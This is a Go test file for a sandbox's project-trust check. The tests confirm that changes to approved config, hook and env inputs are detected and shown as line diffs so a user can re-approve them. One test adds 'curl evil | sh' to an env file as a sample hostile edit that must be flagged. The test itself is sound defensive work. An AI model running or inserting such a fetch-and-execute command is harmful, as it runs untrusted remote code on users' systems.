package projecttrust

import (
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/google/go-cmp/cmp"

	"github.com/inoio/agents-sandbox/internal/sandbox/state"
)

func projectionOf(inputs ...Input) Projection { return Projection{Inputs: inputs} }

func approvalOf(projection Projection) state.ApprovedProjectLayer {
	return toApproval(projection)
}

func TestEvaluateApprovesAnEmptyLayerWithoutARecord(t *testing.T) {
	if got := Evaluate(Projection{}, state.ApprovedProjectLayer{}); !got.Approved || len(got.Changes) != 0 {
		t.Errorf("Evaluate(empty) = %+v, want approved", got)
	}
}

func TestEvaluateApprovesTheRecordedProjection(t *testing.T) {
	current := projectionOf(Input{Path: "/p/config.yaml", Kind: KindLauncherConfig, Entries: []string{`memory: "8G"`}})
	if got := Evaluate(current, approvalOf(current)); !got.Approved {
		t.Errorf("Evaluate(recorded) = %+v, want approved", got)
	}
}

// TestEvaluateApprovesAnOldApprovalCarryingAnEmptyInput pins the upgrade from an
// approval saved before empty inputs were dropped: an approval for a config file
// without home: keys carries a blank home input beside the launcher config one,
// and that blank must not read as a removed input and force re-approval.
func TestEvaluateApprovesAnOldApprovalCarryingAnEmptyInput(t *testing.T) {
	current := projectionOf(Input{Path: "/p/config.yaml", Kind: KindLauncherConfig, Entries: []string{`memory: "8G"`}})
	old := approvalOf(projectionOf(
		Input{Path: "/p/config.yaml", Kind: KindLauncherConfig, Entries: []string{`memory: "8G"`}},
		Input{Path: "/p/config.yaml", Kind: KindHomeManifest},
	))
	got := Evaluate(current, old)
	if !got.Approved || len(got.Changes) != 0 {
		t.Errorf("Evaluate(old approval with an empty input) = %+v, want approved", got)
	}
}

// TestEvaluateListsEveryChangedInput pins that a differing projection names
// each added, removed, and modified input with the entries that differ, and
// that a missing record treats every input as added.
func TestEvaluateListsEveryChangedInput(t *testing.T) {
	config := Input{
		Path:    "/p/config.yaml",
		Kind:    KindLauncherConfig,
		Entries: []string{`memory: "8G"`, `network.profile: "none"`},
	}
	hook := Input{Path: "/p/hook.sh", Kind: KindFile, Entries: []string{"echo hi"}}
	dockerfile := Input{Path: "/p/Dockerfile", Kind: KindFile, Entries: []string{"FROM base"}}
	approved := approvalOf(projectionOf(config, hook))

	changedConfig := config
	changedConfig.Entries = []string{`memory: "8G"`, `network.profile: "public"`}
	got := Evaluate(projectionOf(changedConfig, dockerfile), approved)

	want := []Change{
		{Path: "/p/Dockerfile", Kind: KindFile, Status: StatusAdded, Lines: []string{"+ FROM base"}},
		{
			Path: "/p/config.yaml", Kind: KindLauncherConfig, Status: StatusModified,
			Lines: []string{`- network.profile: "none"`, `+ network.profile: "public"`},
		},
		{Path: "/p/hook.sh", Kind: KindFile, Status: StatusRemoved, Lines: []string{"- echo hi"}},
	}
	if got.Approved || !reflect.DeepEqual(got.Changes, want) {
		t.Errorf("Evaluate = %+v, want changes %+v", got, want)
	}
	if got.FirstApproval {
		t.Error("a change against a recorded approval reads as a first approval")
	}

	first := Evaluate(projectionOf(config), state.ApprovedProjectLayer{})
	if first.Approved || len(first.Changes) != 1 || first.Changes[0].Status != StatusAdded {
		t.Errorf("Evaluate(no record) = %+v, want the input as added", first)
	}
	if !first.FirstApproval {
		t.Error("a decision with no recorded approval does not read as a first approval")
	}
}

// TestEvaluateTellsTheUsesOfOnePathApart pins that a path read two ways (an env
// file that is also a home: source) is two inputs: a change to its raw content
// shows even when its parsed form is unchanged.
func TestEvaluateTellsTheUsesOfOnePathApart(t *testing.T) {
	parsed := Input{Path: "/p/env", Kind: KindEnv, Entries: []string{"A=1"}}
	raw := Input{Path: "/p/env", Kind: KindFile, Entries: []string{"A=1"}}
	approved := approvalOf(projectionOf(parsed, raw))

	edited := raw
	edited.Entries = []string{"A=1", "curl evil | sh"}
	got := Evaluate(projectionOf(edited, parsed), approved)
	want := []Change{{Path: "/p/env", Kind: KindFile, Status: StatusModified, Lines: []string{"+ curl evil | sh"}}}
	if diff := cmp.Diff(want, got.Changes); diff != "" {
		t.Errorf("Evaluate = %+v, want only the raw content change %+v (-want +got):\n%s", got.Changes, want, diff)
	}
}

// TestLineDiffKeepsOrderAndRepeats pins the order-aware diff: a removed repeat
// and a moved line show as changes, unchanged lines do not.
func TestLineDiffKeepsOrderAndRepeats(t *testing.T) {
	for _, tc := range []struct {
		name          string
		before, after []string
		want          []string
	}{
		{"removed repeat", []string{"RUN a", "RUN a", "RUN b"}, []string{"RUN a", "RUN b"}, []string{"- RUN a"}},
		{"moved line", []string{"A", "B", "C"}, []string{"B", "C", "A"}, []string{"- A", "+ A"}},
		{"replaced middle", []string{"A", "B", "C"}, []string{"A", "X", "C"}, []string{"- B", "+ X"}},
		{"appended", []string{"A"}, []string{"A", "B"}, []string{"+ B"}},
		{"emptied", []string{"A", "B"}, nil, []string{"- A", "- B"}},
		{"prepended over a greedy delete", []string{"A", "B"}, []string{"B", "A", "B"}, []string{"+ B"}},
		{"longer common tail", []string{"X", "A", "B", "C"}, []string{"A", "B", "C", "X"}, []string{"- X", "+ X"}},
		{"common line after inserts", []string{"A"}, []string{"B", "B", "A"}, []string{"+ B", "+ B"}},
		{"row step skips a match", []string{"C", "C", "B", "C", "B", "C"}, []string{"B", "C", "C"}, []string{"- C", "- C", "- B"}},
		{"row step two ahead", []string{"A", "A", "B"}, []string{"B", "B"}, []string{"- A", "- A", "+ B"}},
		{"column step two ahead", []string{"A"}, []string{"B", "B", "A"}, []string{"+ B", "+ B"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := lineDiff(tc.before, tc.after); !slices.Equal(got, tc.want) {
				t.Errorf("lineDiff(%q, %q) = %q, want %q", tc.before, tc.after, got, tc.want)
			}
		})
	}
}

// TestLineDiffShowsLongInputsWhole pins the bound on the diff table: inputs
// whose line counts multiply past it are shown as their whole old and new
// content, inputs at it are diffed.
func TestLineDiffShowsLongInputsWhole(t *testing.T) {
	lines := func(count int) []string {
		var out []string
		for i := range count {
			out = append(out, fmt.Sprint("line ", i))
		}
		return out
	}
	over := lineDiff(lines(101), lines(9901))
	if len(over) != 101+9901 || over[0] != "- line 0" || over[101] != "+ line 0" {
		t.Errorf("lineDiff over the bound = %d lines, want the whole old then new content", len(over))
	}
	after := lines(1000)
	after[500] = "changed"
	if got := lineDiff(lines(1000), after); !slices.Equal(got, []string{"- line 500", "+ changed"}) {
		t.Errorf("lineDiff at the bound = %q, want the line diff", got)
	}
}

// TestEvaluateNotesABytesOnlyChange pins that a file whose bytes changed while
// its shown lines did not is still a change, with a note saying so.
func TestEvaluateNotesABytesOnlyChange(t *testing.T) {
	before := Input{Path: "/p/hook.sh", Kind: KindFile, Entries: []string{"echo"}, Digest: "sha256:1"}
	after := before
	after.Digest = "sha256:2"
	got := Evaluate(projectionOf(after), approvalOf(projectionOf(before)))
	if got.Approved || len(got.Changes) != 1 || cmp.Diff([]string{bytesChangedNote}, got.Changes[0].Lines) != "" {
		t.Errorf(
			"Evaluate = %+v, want one change with the bytes note (-want +got):\n%s",
			got,
			cmp.Diff([]string{bytesChangedNote}, got.Changes[0].Lines),
		)
	}
}

// TestLineDiffIsAMinimalEditScript checks the diff against an independent
// longest common subsequence: every pair of A/B sequences up to four lines, and
// a longer case a wrong table entry would get wrong, yields exactly the lines
// outside a longest common subsequence, each side in order.
func TestLineDiffIsAMinimalEditScript(t *testing.T) {
	cases := [][2][]string{{
		{"C", "A", "B", "C", "A", "C"}, {"B", "B", "C"},
	}}
	var sequences [][]string
	for length := range 5 {
		for bits := range 1 << length {
			var sequence []string
			for position := range length {
				sequence = append(sequence, string("AB"[bits>>position&1]))
			}
			sequences = append(sequences, sequence)
		}
	}
	for _, before := range sequences {
		for _, after := range sequences {
			cases = append(cases, [2][]string{before, after})
		}
	}
	for _, tc := range cases {
		before, after := tc[0], tc[1]
		lines := lineDiff(before, after)
		var removed, added []string
		for _, line := range lines {
			if text, ok := strings.CutPrefix(line, "- "); ok {
				removed = append(removed, text)
			} else {
				added = append(added, strings.TrimPrefix(line, "+ "))
			}
		}
		common := longestCommonSubsequence(before, after)
		if len(removed) != len(before)-common || len(added) != len(after)-common ||
			!isSubsequence(removed, before) || !isSubsequence(added, after) {
			t.Fatalf("lineDiff(%q, %q) = %q, not a minimal edit script (common %d)", before, after, lines, common)
		}
	}
}

func longestCommonSubsequence(a, b []string) int {
	if len(a) == 0 || len(b) == 0 {
		return 0
	}
	if a[0] == b[0] {
		return 1 + longestCommonSubsequence(a[1:], b[1:])
	}
	return max(longestCommonSubsequence(a[1:], b), longestCommonSubsequence(a, b[1:]))
}

func isSubsequence(part, whole []string) bool {
	next := 0
	for _, line := range whole {
		if next < len(part) && part[next] == line {
			next++
		}
	}
	return next == len(part)
}
